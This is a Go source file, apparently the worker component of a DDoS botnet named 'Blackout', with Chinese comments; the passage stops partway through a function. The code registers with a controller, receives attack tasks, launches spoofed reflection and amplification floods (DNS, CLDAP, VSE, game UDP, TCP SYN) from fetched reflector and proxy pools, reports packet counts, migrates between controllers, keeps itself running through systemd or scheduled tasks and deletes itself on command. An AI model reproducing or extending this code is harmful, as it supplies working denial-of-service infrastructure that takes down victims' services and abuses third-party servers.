	if w.maxBWMbps <= 0 {
		if fails == 1 {
			log.Printf("[worker] heartbeat failure — monitoring (no bandwidth limit, no throttling)")
		}
		return
	}
	switch fails {
	case 1:
		log.Printf("[worker] heartbeat failure — monitoring")
	case 2:
		log.Printf("[worker] heartbeat failure x2 — halving bandwidth limit")
		atomic.StoreInt32(&w.degraded, 1)
		// 新降级轮次：复位恢复档位，避免上一轮遗留的 recoveryStep 导致
		// 本轮升档空操作（switch 无对应 case）后误判恢复完成、带宽永久卡死
		w.recoveryStep = 0
		// 单位 bytes/s：maxBWMbps Mbps = maxBWMbps*125000 B/s，减半后至少保底 1 Mbps
		halfBps := max(int64(w.maxBWMbps)*62500, 125000)
		attack.SetGlobalRateLimiter(0, halfBps)
		log.Printf("[worker] bandwidth limit reduced to ~%d Mbps", halfBps/125000)
	case 3:
		atomic.StoreInt32(&w.degraded, 1)
		w.recoveryStep = 0
		// 1 Mbps survival mode（125000 B/s）
		attack.SetGlobalRateLimiter(0, 125000)
		log.Printf("[worker] bandwidth limit reduced to 1 Mbps — survival mode")
	default:
		atomic.StoreInt32(&w.degraded, 1)
		w.recoveryStep = 0
		// 0.1 Mbps（12500 B/s）
		attack.SetGlobalRateLimiter(0, 12500)
		log.Printf("[worker] TX nearly paused (0.1 Mbps)")
	}
}

func (w *Worker) hasActiveTask() bool {
	w.tasksMu.Lock()
	defer w.tasksMu.Unlock()
	return len(w.activeTasks) > 0 || len(w.activeComboTasks) > 0
}

func (w *Worker) stopAllAttacks() {
	w.tasksMu.Lock()
	tasks := w.activeTasks
	comboTasks := w.activeComboTasks
	w.activeTasks = make(map[string]*attack.AttackSession)
	w.activeComboTasks = make(map[string]*attack.ComboSession)
	w.tasksMu.Unlock()

	for id, s := range tasks {
		log.Printf("[worker] emergency stop: task %s", id)
		s.Stop()
	}
	for id, s := range comboTasks {
		log.Printf("[worker] emergency stop: combo task %s", id)
		s.Stop()
	}
	// 0.1 Mbps 应急限速，等待重连恢复。
	// 恢复由 restoreBandwidthLimit 负责（断连结束/退出恢复阶梯时调用）——
	// 任何新增的限速点都必须保证有对应复位路径，否则节点会永久卡在降级档。
	attack.SetGlobalRateLimiter(0, 12500)
}

// restoreBandwidthLimit 复位全局限速到配置值：maxBWMbps>0 → 对应 B/s；
// maxBWMbps<=0（默认不限速）→ 0（清空限速器）。
// 用于撤销 stopAllAttacks 的应急限速与恢复阶梯中的降级档位。
func (w *Worker) restoreBandwidthLimit() {
	if w.maxBWMbps > 0 {
		attack.SetGlobalRateLimiter(0, int64(w.maxBWMbps)*125000)
	} else {
		attack.SetGlobalRateLimiter(0, 0)
	}
}

// reportActiveTasksComplete 更新/退出前把进行中任务的完成状态上报给
// Controller（HTTP fallback 通道）。与 stopAllAttacks 配合：
// 先上报再停攻击，避免进程即将被替换/退出时完成信息丢失，
// 导致 Controller 任务停留 running 直到超时重试整段重跑。
func (w *Worker) reportActiveTasksComplete() {
	w.tasksMu.Lock()
	tasks := w.activeTasks
	comboTasks := w.activeComboTasks
	w.tasksMu.Unlock()

	for id, s := range tasks {
		snap := s.Snapshot()
		log.Printf("[worker] reporting task %s complete before restart (%d pkts)", id, snap.PacketsSent)
		w.reportCompleteViaHTTP(id, snap)
	}
	for id, cs := range comboTasks {
		snap := cs.Snapshot()
		log.Printf("[worker] reporting combo task %s complete before restart (%d pkts)", id, snap.PacketsSent)
		w.reportCompleteViaHTTP(id, snap)
	}
}

func (w *Worker) fetchProxy() {
	if w.proxySource == "none" || w.proxySource == "" {
		return
	}

	var data []byte
	var err error

	if w.proxySource == "controller" {
		controllerHTTP := w.ctrlBaseURL() + "/api/proxy"
		resp, httpErr := w.ctrlHTTPClient.Get(controllerHTTP)
		if httpErr != nil {
			log.Printf("[proxy] failed to fetch from controller: %v", httpErr)
			return
		}
		defer resp.Body.Close()
		data, err = io.ReadAll(resp.Body)
	} else {
		data, err = os.ReadFile(w.proxySource)
	}

	if err != nil {
		log.Printf("[proxy] failed: %v", err)
		return
	}

	n := attack.LoadProxiesFromData(data)
	if n > 0 {
		log.Printf("[proxy] loaded %d proxies", n)
	}
}

func (w *Worker) fetchDNSAmp() {
	url := w.ctrlBaseURL() + "/api/dnsamp"

	resp, err := w.ctrlHTTPClient.Get(url)
	if err != nil {
		return
	}
	defer resp.Body.Close()

	var result struct {
		Domain  string   `json:"domain"`
		Domains []string `json:"domains"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&result); err != nil {
		return
	}
	if result.Domains != nil {
		// 显式同步（空列表=Controller 已清空，禁用 DNS 放大，不回退内置）
		attack.SetDomainsExplicit(result.Domains)
		log.Printf("[dns] loaded %d amp domains", len(result.Domains))
	}
	if result.Domain != "" {
		attack.SetAmpDomain(result.Domain)
		log.Printf("[dns] amp domain: %s", result.Domain)
	}
}

func (w *Worker) register() error {
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	// 补传系统信息：CPU 核数/内存/带宽/地理位置，让 Controller 在注册时
	// 就能完整展示节点，无需等首个心跳（之前这些字段全为空）
	stats := collectSystemStats()
	// 重注册（unknown node 自愈）必须用分配后的 ID：
	// Controller 的 kicked 表按分配后 ID 登记，用原始 ID 重注册
	// 会让被踢节点借 ID 冲突重分配"复活"
	regID := w.id
	if w.assignedID != "" {
		regID = w.assignedID
	}
	resp, err := w.client.Register(ctx, &pb.RegisterRequest{
		WorkerId:      regID,
		AuthToken:     w.authToken,
		IsWindows:     w.isWindows,
		Tags:          []string{"vse", "l4", "l7"},
		CpuCores:      int32(runtime.NumCPU()),
		MemoryMb:      stats.MemoryMB,
		BandwidthMbps: int32(w.maxBWMbps),
		Location:      w.workerLocation,
	})
	if err != nil {
		return err
	}
	if !resp.Success {
		return fmt.Errorf("registration rejected: %s", resp.Message)
	}

	if resp.AssignedId != "" && resp.AssignedId != regID {
		log.Printf("[worker] ID reassigned: %s -> %s", regID, resp.AssignedId)
		w.setAssignedID(resp.AssignedId)
	} else {
		w.setAssignedID(regID)
	}

	log.Printf("[worker] registered as %s", regID)
	return nil
}

func (w *Worker) deregister() {
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	w.client.Deregister(ctx, &pb.DeregisterRequest{
		WorkerId:  w.assignedID,
		AuthToken: w.authToken,
	})
	if w.conn != nil {
		w.conn.Close()
	}
}

func (w *Worker) heartbeat() error {
	stats := collectSystemStats()
	atomic.StoreInt32(&w.lastCPUPercent, stats.CPUPercent)
	atomic.StoreInt64(&w.lastMemoryMB, stats.MemoryMB)

	// 心跳超时：空闲 10s；攻击中放宽到 30s——带宽打满时 TCP 心跳包
	// 排队/重传可能远超 10s，短超时会让心跳持续失败。攻击中失败已
	// 不会降带宽/停攻击，这里进一步降低误判频率。
	hbTimeout := 10 * time.Second
	if w.hasActiveTask() {
		hbTimeout = 30 * time.Second
	}
	ctx, cancel := context.WithTimeout(context.Background(), hbTimeout)
	defer cancel()
	resp, err := w.client.Heartbeat(ctx, &pb.HeartbeatRequest{
		WorkerId:     w.assignedID,
		AuthToken:    w.authToken,
		CpuPercent:   float64(stats.CPUPercent),
		MemoryUsedMb: stats.MemoryMB,
	})
	if err != nil {
		// 认证失败（token 被撤销/更换）：继续心跳只会无限失败并触发
		// 熔断钳制（stopAllAttacks 的 0.1Mbps），节点变成"活着但瘫痪"
		// 的僵尸——直接退出，由部署流程重新下发凭据
		if strings.Contains(err.Error(), "invalid token") {
			log.Printf("[worker] authentication failed (token invalid or revoked), exiting")
			os.Exit(1)
		}
		// Controller 重启后节点表清空，心跳会返回 unknown node：
		// 自动重新注册自愈，否则 worker 会永久失联收不到新任务
		if strings.Contains(err.Error(), "unknown node") {
			if regErr := w.register(); regErr == nil {
				log.Printf("[worker] re-registered after unknown node: %s", w.assignedID)
			} else {
				// 注册被拒（如节点已被踢出）：不再无限重试，
				// 立即执行踢出流程（写标记 + 停服务 + 退出），防止复活
				log.Printf("[worker] re-register failed: %v", regErr)
				if strings.Contains(regErr.Error(), "kicked") {
					log.Printf("[worker] register rejected because node is kicked — self-exiting")
					w.kickSelf()
				}
			}
		}
		return err
	}

	if resp.Kick {
		// 被 Controller 踢出：停止所有攻击 → 注销 → 删除自身二进制 → 退出进程
		log.Printf("[worker] KICKED by controller, exiting and removing self")
		w.kickSelf()
	}

	// 环境迁移：旧 controller 进入迁移模式，心跳携带新 controller 地址。
	// worker 停止攻击 → 持久化配置 → 更新自启参数 → 断开旧连接 → 重连注册。
	if resp.ReconfigureController != "" {
		w.handleReconfigure(resp.ReconfigureController, resp.ReconfigureToken)
		// 迁移后旧 controller 的挂起任务/取消指令不再有意义，直接返回
		return nil
	}

	if resp.CancelTaskId != "" {
		w.safeStopTask(resp.CancelTaskId)
	}

	if resp.PendingTask != nil {
		w.safeStartTask(resp.PendingTask)
	}

	return nil
}

// handleReconfigure 环境迁移：切换到新 controller。
// 幂等：目标地址与当前一致时忽略（重复心跳无害）。
func (w *Worker) handleReconfigure(newController, newToken string) {
	curController, curToken, _ := w.getConfig()
	if newController == curController && (newToken == "" || newToken == curToken) {
		log.Printf("[migrate] already configured for %s, ignoring", newController)
		return
	}
	log.Printf("[migrate] switching controller: %s -> %s", curController, newController)

	// 1. 停止本地攻击（迁移场景旧任务作废，无需向旧 controller 上报完成）
	w.stopAllAttacks()

	// 2. 持久化连接配置：进程重启/系统重启后仍连新 controller
	effectiveToken := curToken
	if newToken != "" && newToken != curToken {
		effectiveToken = newToken
	}
	if err := saveWorkerConf(workerConf{Controller: newController, Token: effectiveToken, HTTPPort: w.httpPort}); err != nil {
		log.Printf("[migrate] failed to save worker.conf: %v", err)
	}

	// 3. 更新开机自启参数（systemd unit / 计划任务），不重启服务避免双开
	if err := writeAutoStartConfig(newController, effectiveToken, w.httpPort, w.transportArgs()...); err != nil {
		log.Printf("[migrate] auto-start config update failed: %v", err)
	}

	// 4. 断开旧连接，重连新 controller 并注册
	if w.conn != nil {
		w.conn.Close()
	}
	w.setReconfigure(newController, effectiveToken)
	if err := w.Connect(); err != nil {
		log.Printf("[migrate] connect to %s failed: %v (retrying next heartbeat)", newController, err)
		return
	}
	if err := w.register(); err != nil {
		log.Printf("[migrate] register at %s failed: %v", newController, err)
		return
	}
	_, _, newID := w.getConfig()
	log.Printf("[migrate] re-registered at %s as %s", newController, newID)
	// 迁移瞬间的失败不应触发熔断，重置计数
	atomic.StoreInt32(&w.heartbeatFailStreak, 0)
	// 长断连/恢复状态复位：新连接从满速开始
	w.disconnectStart = time.Time{}
	w.longDisconnect = false
	atomic.StoreInt32(&w.degraded, 0)
	if w.maxBWMbps > 0 {
		attack.SetGlobalRateLimiter(0, int64(w.maxBWMbps)*125000)
	} else {
		attack.SetGlobalRateLimiter(0, 0)
	}
	log.Printf("[migrate] migration to %s complete", newController)
}

// kickMarkerFile 踢出标记：存在则 worker 启动即退出（防 systemd 自动拉起复活）
const kickMarkerFile = "data/kicked"

// IsKicked 判断本机是否被踢出（存在 data/kicked 标记文件）
func IsKicked() bool {
	_, err := os.Stat(kickMarkerFile)
	return err == nil
}

// kickSelf 踢出处理：写踢出标记 → 停 systemd/计划任务 → 停止攻击 →
// deregister → 删除自身 → 退出
func (w *Worker) kickSelf() {
	// 1. 写踢出标记：即使 systemd 立刻重启，新进程也会检测到标记直接退出
	os.MkdirAll("data", 0755)
	if err := os.WriteFile(kickMarkerFile, []byte("kicked "+time.Now().Format(time.RFC3339)), 0644); err != nil {
		log.Printf("[worker] kick: failed to write marker: %v", err)
	} else {
		log.Printf("[worker] kick: marker written to %s", kickMarkerFile)
	}

	// 2. 尝试停止并禁用 systemd 服务 / Windows 计划任务（防自动重启）
	w.disableAutoRestart()

	// 3. 停止所有攻击 → 注销
	w.stopAllAttacks()
	w.deregister()

	// 4. 尝试删除自身二进制（Linux 可删除运行中的文件；失败仅记录）
	if exe, err := os.Executable(); err == nil {
		if err := os.Remove(exe); err != nil {
			log.Printf("[worker] kick: failed to remove self binary: %v", err)
		} else {
			log.Printf("[worker] kick: self binary removed")
		}
	}

	log.Printf("[worker] kick: bye")
	os.Exit(0)
}

// disableAutoRestart 停止并禁用 systemd 服务（Linux）/ Windows 计划任务，
// 防止 worker 退出后被自动拉起而复活。
func (w *Worker) disableAutoRestart() {
	if runtime.GOOS == "windows" {
		// 分两步直传参数（避免 cmd /c 拼接的引号/转义问题）
		out, err := exec.Command("schtasks", "/end", "/tn", "BlackoutWorker").CombinedOutput()
		if err != nil {
			log.Printf("[worker] kick: schtasks /end failed: %v (%s)", err, strings.TrimSpace(string(out)))
		}
		out, err = exec.Command("schtasks", "/delete", "/tn", "BlackoutWorker", "/f").CombinedOutput()
		if err != nil {
			log.Printf("[worker] kick: schtasks /delete failed: %v (%s)", err, strings.TrimSpace(string(out)))
		} else {
			log.Printf("[worker] kick: scheduled task removed")
		}
		return
	}
	// Linux：stop + disable 服务，防止 Restart=always 拉起
	if out, err := exec.Command("systemctl", "stop", "blackout-worker").CombinedOutput(); err != nil {
		log.Printf("[worker] kick: systemctl stop failed (may not be a service): %v", err)
	} else {
		log.Printf("[worker] kick: systemd service stopped (%s)", strings.TrimSpace(string(out)))
	}
	if out, err := exec.Command("systemctl", "disable", "blackout-worker").CombinedOutput(); err != nil {
		log.Printf("[worker] kick: systemctl disable failed (may not be a service): %v", err)
	} else {
		log.Printf("[worker] kick: systemd service disabled (%s)", strings.TrimSpace(string(out)))
	}
}

// safeStopTask/safeStartTask 包一层 recover：任务参数来自 Controller，
// 任何意外 panic 都不能击穿心跳主循环导致整个 worker 崩溃。
func (w *Worker) safeStopTask(taskID string) {
	defer func() {
		if r := recover(); r != nil {
			log.Printf("[worker] PANIC recovered in stopTask %s: %v", taskID, r)
		}
	}()
	w.stopTask(taskID)
}

func (w *Worker) safeStartTask(task *pb.AttackTask) {
	defer func() {
		if r := recover(); r != nil {
			log.Printf("[worker] PANIC recovered in startTask %s: %v", task.TaskId, r)
		}
	}()
	w.startTask(task)
}

func (w *Worker) startTask(task *pb.AttackTask) {
	w.tasksMu.Lock()
	_, exists := w.activeTasks[task.TaskId]
	w.tasksMu.Unlock()
	if exists {
		return
	}

	method := task.Method
	// 兜底 1（controller 默认已开）：即使任务未开启 fallback，
	// 不支持伪造的 worker 执行反射器攻击也永远无法到达目标（响应打回自己），
	// 强制降级为普通 UDP 并告警
	if !w.canSpoofIP.Load() && isReflectorMethod(method) {
		if !task.FallbackToUdp {
			log.Printf("[worker] task %s: reflector %s but spoof unavailable & fallback off — FORCED fallback to udp_stdhex", task.TaskId, method)
		} else {
			log.Printf("[worker] task %s: reflector %s → fallback to UDP (spoof not available)", task.TaskId, method)
		}
		method = "udp_stdhex"
	}

	targets := parseTargets(task.Target)
	cfg := attack.AttackConfig{
		Target:       task.Target,
		Targets:      targets,
		Method:       method,
		Duration:     int(task.Duration),
		Threads:      int(task.Threads),
		PacketSize:   int(task.PacketSize),
		Mix:          task.Mix,
		Game:         task.Game,
		RateLimitPPS: task.RateLimitPps,
		RateLimitBPS: task.RateLimitBps,
		BurstMode:    task.BurstMode,
		JitterMs:     int(task.JitterMs),
		CanSpoofIP:   w.canSpoofIP.Load(),
	}

	log.Printf("[worker] starting task %s: %s targets=%d", task.TaskId, method, len(targets))

	if method == "combo" {
		w.startComboTask(task)
		return
	}

	// 反射器类与 ARK 需在分派前注入池/配置（依赖本机部署环境）
	switch method {
	case "vse_reflector":
		w.fetchReflectorsFromPoolInto(&cfg.Targets, "vse")
	case "dns_reflector":
		w.fetchDNSAmp()
		w.fetchReflectorsFromPoolInto(&cfg.Targets, "dns")
	case "cldap_reflector":
		w.fetchReflectorsFromPoolInto(&cfg.Targets, "cldap")
	case "game_udp":
		// ARK 智能攻击：支持伪造时预拉反射器池走反射放大；
		// 不支持伪造时攻击引擎自动走直连两段式（绝不伪源打自己）
		if strings.EqualFold(task.Game, "ark") && w.canSpoofIP.Load() {
			w.fetchReflectorsFromPoolInto(&cfg.Targets, "vse")
		}
	}

	// 统一分派（attack.StartMethod 为唯一方法清单来源，含 tcp_syn_spoof）
	session := attack.StartMethod(cfg)
	if session == nil {
		log.Printf("[worker] unknown method: %s", method)
		return
	}

	w.tasksMu.Lock()
	w.activeTasks[task.TaskId] = session
	w.tasksMu.Unlock()
	go w.streamStats(task.TaskId, session)
}

func (w *Worker) stopTask(taskID string) {
	w.tasksMu.Lock()
	session, ok := w.activeTasks[taskID]
	if ok {
		delete(w.activeTasks, taskID)
	}
	comboSession, comboOk := w.activeComboTasks[taskID]
	if comboOk {
		delete(w.activeComboTasks, taskID)
	}
	w.tasksMu.Unlock()

	if ok {
		log.Printf("[worker] stopping task %s", taskID)
		session.Stop()
	}
	if comboOk {
		log.Printf("[worker] stopping combo task %s", taskID)
		comboSession.Stop()
	}
}

func (w *Worker) getStatsInterval() time.Duration {
	latency := atomic.LoadInt64(&w.lastHeartbeatLatency)
	if latency > 2000 {
		return 2 * time.Second
	}
	if latency > 1000 {
		return 1 * time.Second
	}
	return time.Duration(atomic.LoadInt32(&w.statsIntervalMs)) * time.Millisecond
}

func (w *Worker) streamStats(taskID string, session *attack.AttackSession) {
	defer func() {
		<-session.DoneChan
		w.tasksMu.Lock()
		delete(w.activeTasks, taskID)
		w.tasksMu.Unlock()
	}()

	// 快照配置：assignedID/authToken 可能被主循环（重注册/迁移）改写，
	// 此 goroutine 后续只使用本次快照，避免数据竞争
	_, authToken, assignedID := w.getConfig()

	// stats 流携带 worker token：Controller 端据此认证，
	// 否则任何能连通 gRPC 端口的对端都能伪造统计
	streamCtx := metadata.AppendToOutgoingContext(context.Background(),
		"authorization", "Bearer "+authToken)
	stream, err := w.client.ReportStats(streamCtx)
	if err != nil {
		log.Printf("[worker] stats stream error (task %s continues without reporting): %v", taskID, err)
		// 流建不起来但攻击还在跑：等攻击结束后再上报完成
		<-session.DoneChan
		snap := session.Snapshot()
		w.reportCompleteViaHTTP(taskID, snap)
		return
	}

	interval := w.getStatsInterval()
	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	done := make(chan struct{})
	go func() {
		<-session.DoneChan
		close(done)
	}()

	adjustTicker := time.NewTicker(3 * time.Second)
	defer adjustTicker.Stop()

	for {
		select {
		case <-done:
			snap := session.Snapshot()
			// 最终完成推送必须检查错误：流恰在完成瞬间断开时
			// 静默丢失会触发 Controller 超时重试、整段重跑任务，
			// 因此失败时补 HTTP fallback
			if err := stream.Send(&pb.WorkerStatsPush{
				TaskId:         taskID,
				WorkerId:       assignedID,
				PacketsSent:    snap.PacketsSent,
				BytesSent:      snap.BytesSent,
				Errors:         snap.Errors,
				CurrentPps:     snap.PPS,
				CurrentBps:     snap.BPS,
				ElapsedSeconds: snap.Elapsed,
				Finished:       true,
			}); err != nil {
				w.reportCompleteViaHTTP(taskID, snap)
				log.Printf("[worker] final stats push failed for task %s, fallback to HTTP: %v", taskID, err)
			}
			stream.CloseAndRecv()
			log.Printf("[worker] task %s completed: %d pkts", taskID, snap.PacketsSent)
			return
		case <-adjustTicker.C:
			newInterval := w.getStatsInterval()
			if newInterval != interval {
				interval = newInterval
				ticker.Reset(interval)
			}
		case <-ticker.C:
			snap := session.Snapshot()
			if err := stream.Send(&pb.WorkerStatsPush{
				TaskId:         taskID,
				WorkerId:       assignedID,
				PacketsSent:    snap.PacketsSent,
				BytesSent:      snap.BytesSent,
				Errors:         snap.Errors,
				CurrentPps:     snap.PPS,
				CurrentBps:     snap.BPS,
				ElapsedSeconds: snap.Elapsed,
				Finished:       false,
			}); err != nil {
				log.Printf("[worker] stats send failed for task %s, stopping reports: %v", taskID, err)
				// 注意：流失败不能上报"完成"——攻击仍在进行，提前上报会让
				// Controller 误判任务完成而不再跟踪。等攻击真正结束（done）
				// 后补报完成状态（HTTP fallback），否则 Controller 只能超时
				// 重试、整段重跑任务。
				<-done
				snap = session.Snapshot()
				w.reportCompleteViaHTTP(taskID, snap)
				log.Printf("[worker] task %s completed (reported via HTTP fallback after stream loss)", taskID)
				return
			}
		}
	}
}

func (w *Worker) reportCompleteViaHTTP(taskID string, snap attack.AttackSnapshot) {
	// 快照配置：可能被 stats goroutine 与主循环（更新前上报）并发调用
	_, authToken, assignedID := w.getConfig()
	url := w.ctrlBaseURL()
	body := fmt.Sprintf(
		`{"task_id":"%s","worker_id":"%s","packets_sent":%d,"bytes_sent":%d,"errors":%d,"current_pps":%d,"current_bps":%d,"elapsed_seconds":%f}`,
		taskID, assignedID, snap.PacketsSent, snap.BytesSent, snap.Errors, snap.PPS, snap.BPS, snap.Elapsed,
	)

	// 完成上报失败会触发 Controller 超时重试、整段攻击重跑：
	// 重试 3 次（间隔递增），最大程度保证 Controller 收到完成状态
	for attempt := 1; attempt <= 3; attempt++ {
		req, err := http.NewRequest("POST", url+"/api/tasks/complete", strings.NewReader(body))
		if err != nil {
			log.Printf("[worker] http fallback build request error: %v", err)
			return
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Authorization", "Bearer "+authToken)
		resp, err := w.ctrlHTTPClient.Do(req)
		if err != nil {
			log.Printf("[worker] http fallback complete error (attempt %d/3): %v", attempt, err)
			time.Sleep(time.Duration(attempt) * 3 * time.Second)
			continue
		}
		resp.Body.Close()
		if resp.StatusCode != 200 {
			log.Printf("[worker] http fallback complete http %d (attempt %d/3)", resp.StatusCode, attempt)
			time.Sleep(time.Duration(attempt) * 3 * time.Second)
			continue
		}
		log.Printf("[worker] http fallback: task %s completion reported", taskID)
		return
	}
	log.Printf("[worker] http fallback: task %s completion report FAILED after 3 attempts", taskID)
}

// fetchReflectorsFromPoolInto 优先从本地池获取反射器，失败时 fallback 到 Controller
func (w *Worker) fetchReflectorsFromPoolInto(targets *[]string, game string) {
	// 优先使用本地池（仅当已就绪）
	if w.useLocalPool && w.localPool != nil && w.localPool.IsReady() {
		reflectors := w.localPool.GetReflectors(game, 1000)
		if len(reflectors) > 0 {
			*targets = reflectors
			log.Printf("[reflector] using local pool: %d reflectors (game=%s)", len(reflectors), game)
			return
		}
		log.Printf("[reflector] local pool empty, fallback to controller (game=%s)", game)
	} else if w.useLocalPool && w.localPool != nil && !w.localPool.IsReady() {
		log.Printf("[reflector] local pool not ready, fallback to controller (game=%s)", game)
	}

	// Fallback: 从 Controller 拉取
	w.fetchReflectorsInto(targets, game)
}

func (w *Worker) fetchReflectorsInto(targets *[]string, poolID string) {
	cached := w.getReflectorCache(poolID)
	if len(cached) > 0 {
		*targets = cached
		return
	}

	// 记录当前池版本，供后续缓存校验复用；版本不可得时缓存仍可用（按 TTL 刷新）
	version := ""
	if poolID != "" {
		version = w.fetchPoolVersion(poolID)
	}

	url := w.ctrlBaseURL() + "/api/reflectors/all"
	if poolID != "" {
		url += "?pool=" + poolID
	}

	resp, err := w.ctrlHTTPClient.Get(url)
	if err != nil {
		log.Printf("[reflector] fetch failed: %v", err)
		return
	}
	defer resp.Body.Close()

	var remoteTargets []string
	if err := json.NewDecoder(resp.Body).Decode(&remoteTargets); err != nil {
		log.Printf("[reflector] decode failed: %v", err)
		return
	}

	w.reflectorMu.Lock()
	w.reflectorCache[poolID] = remoteTargets
	if poolID != "" {
		w.reflectorVersions[poolID] = version
	}
	w.reflectorLastFetch[poolID] = time.Now()
	w.reflectorMu.Unlock()
	*targets = remoteTargets
	log.Printf("[reflector] loaded %d reflectors from controller (pool=%s version=%s)", len(remoteTargets), poolID, version)
}

// getReflectorCache 返回指定池的缓存（按 poolID 分槽，避免跨池污染）。
func (w *Worker) getReflectorCache(poolID string) []string {
	w.reflectorMu.Lock()
	defer w.reflectorMu.Unlock()
	if len(w.reflectorCache[poolID]) == 0 {
		return nil
	}
	if poolID != "" && w.reflectorVersions[poolID] == "" {
		// 该池版本从未核对过，无法确认缓存仍与服务端一致
		return nil
	}
	if time.Since(w.reflectorLastFetch[poolID]) > 5*time.Minute {
		w.refreshReflectorCacheLocked(poolID)
	}
	if len(w.reflectorCache[poolID]) == 0 {
		return nil
	}
	if poolID != "" && w.reflectorVersions[poolID] == "" {
		return nil
	}
	return w.reflectorCache[poolID]
}

// fetchPoolVersion 查询指定池的服务端版本号；失败返回空串。
func (w *Worker) fetchPoolVersion(poolID string) string {
	versionURL := w.ctrlBaseURL() + "/api/reflectors/version?game=" + poolID

	resp, err := w.ctrlHTTPClient.Get(versionURL)
	if err != nil {
		return ""
	}
	defer resp.Body.Close()

	var v struct {
		Version string `json:"version"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&v); err != nil {
		return ""
	}
	return v.Version
}

// refreshReflectorCacheLocked 刷新指定池缓存；调用方必须持有 reflectorMu。
func (w *Worker) refreshReflectorCacheLocked(poolID string) {
	// 仅对具名池做版本校验：版本一致说明缓存仍有效，刷新时间戳即可；
	// "all"（poolID 为空）直接按 TTL 全量重拉。
	version := ""
	if poolID != "" {
		version = w.fetchPoolVersion(poolID)
		if version == "" {
			return // 版本不可得，保留旧缓存等待下次重试
		}
		if version == w.reflectorVersions[poolID] {
			w.reflectorLastFetch[poolID] = time.Now()
			return
		}
	}

	allURL := w.ctrlBaseURL() + "/api/reflectors/all"
	if poolID != "" {
		allURL += "?pool=" + poolID
	}
	resp2, err := w.ctrlHTTPClient.Get(allURL)
	if err != nil {
		return
	}
	defer resp2.Body.Close()

	var targets []string
	if err := json.NewDecoder(resp2.Body).Decode(&targets); err != nil {
		return
	}

	w.reflectorCache[poolID] = targets
	if poolID != "" {
		w.reflectorVersions[poolID] = version
	}
	w.reflectorLastFetch[poolID] = time.Now()
	log.Printf("[reflector] cache refreshed: %d targets (pool=%s version=%s)", len(targets), poolID, version)
}

func (w *Worker) autoTuneThreads() {
	// 熔断降级期间不做 CPU 自调优，否则会覆盖 handleHeartbeatFailure
	// 设置的降级带宽，抵消熔断保护。恢复后由 recovery 分支清除 degraded。
	if atomic.LoadInt32(&w.degraded) == 1 {
		return
	}
	cpu := atomic.LoadInt32(&w.lastCPUPercent)
	if cpu == 0 {
		return
	}

	// 无带宽限制时，自动调优无效（scaleAttacks 会直接返回）
	if w.maxBWMbps <= 0 {
		return
	}

	factor := w.autoTuneFactor

	switch {
	case cpu > autoTuneTargetCPU:
		// 比例降级：每超出目标 CPU 1%，带宽因子减 0.05，
		// 只降到刚好能压回 90% 以内，不再固定砍 20% 浪费性能
		over := float64(cpu - autoTuneTargetCPU)
		newFactor := factor - 0.05*over
		if newFactor < autoTuneMinFactor {
			newFactor = autoTuneMinFactor
		}
		if newFactor != factor {
			w.autoTuneFactor = newFactor
			w.lowCPUCounter = 0
			w.scaleAttacks(newFactor)
			log.Printf("[autotune] CPU %d%% > %d%%, factor → %.2f", cpu, autoTuneTargetCPU, newFactor)
		}
	case cpu < autoTuneRecoverCPU && factor < 1.0:
		// 低负载回升：连续 3 次检查（45s）确认稳定后每次升 0.1，直到满速
		w.lowCPUCounter++
		if w.lowCPUCounter >= 3 {
			w.lowCPUCounter = 0
			newFactor := factor + 0.1
			if newFactor > 1.0 {
				newFactor = 1.0
			}
			w.autoTuneFactor = newFactor
			w.scaleAttacks(newFactor)
			log.Printf("[autotune] CPU %d%% < %d%% sustained, factor → %.2f", cpu, autoTuneRecoverCPU, newFactor)
		}
	default:
		// CPU 在 60%-90% 之间：不动，保持当前因子
		w.lowCPUCounter = 0
	}
}

func (w *Worker) scaleAttacks(factor float64) {
	// Note: AttackSession doesn't expose thread count for scaling.
	// Instead, we adjust the global bandwidth limiter as a proxy.
	// This affects all running attacks uniformly.
	if w.maxBWMbps <= 0 {
		// 无带宽限制时，自动调优无意义
		return
	}
	currentBps := int64(float64(w.maxBWMbps) * 125000 * factor)
	if factor < 1.0 && currentBps < 125000 {
		currentBps = 125000 // 最低保持 1 Mbps（原为 100 Mbps 的 12500000，小带宽机器降级反而放大）
	}
	attack.SetGlobalRateLimiter(0, currentBps)
	log.Printf("[autotune] bandwidth limiter adjusted to %s (%.0f%% of %d Mbps)",
		formatBps(currentBps), factor*100, w.maxBWMbps)
}

func parseTargets(target string) []string {
	if !strings.Contains(target, "\n") {
		t := strings.TrimSpace(target)
		if t == "" {
			return nil
		}
		return []string{t}
	}
	var result []string
	for line := range strings.SplitSeq(target, "\n") {
		line = strings.TrimSpace(line)
		if line != "" {
			result = append(result, line)
		}
	}
	if len(result) > 0 {
		return result
	}
	return []string{strings.TrimSpace(target)}
}

func gamePrefix(game string) []byte {
	switch strings.ToLower(game) {
	case "pubg":
		return []byte("PUBG")
	case "ark":
		return []byte("ARK")
	case "fortnite":
		return []byte("FORT")
	default:
		return []byte("GAME")
	}
}

func (w *Worker) startComboTask(task *pb.AttackTask) {
	w.tasksMu.Lock()
	_, exists := w.activeComboTasks[task.TaskId]
	w.tasksMu.Unlock()
	if exists {
		return
	}

	targets := parseTargets(task.Target)
	cfg := attack.AttackConfig{
		Target:       task.Target,
		Targets:      targets,
		Method:       task.Method,
		Duration:     int(task.Duration),
		Threads:      int(task.Threads),
		PacketSize:   int(task.PacketSize),
		Mix:          task.Mix,
		Game:         task.Game,
		RateLimitPPS: task.RateLimitPps,
		RateLimitBPS: task.RateLimitBps,
		BurstMode:    task.BurstMode,
		JitterMs:     int(task.JitterMs),
	}

	// 每个子攻击独立取目标池：只有反射器子攻击填入反射器列表，
	// 直接攻击类子攻击保持 Targets=nil（打向 Target 即受害者）。
	// 此前所有子攻击共享一个反射器列表，导致 udp/tcp/http 子攻击
	// 打向反射器而非受害者、dns/cldap 子攻击拿到游戏服列表的错配。
	needDNS := false
	subCfgs := make([]attack.AttackConfig, 0, len(task.SubAttacks))
	for _, sub := range task.SubAttacks {
		subMethod := sub.Method
		// 与单任务一致：不支持伪造时强制降级，避免无效反射攻击
		if !w.canSpoofIP.Load() && isReflectorMethod(subMethod) {
			if !task.FallbackToUdp {
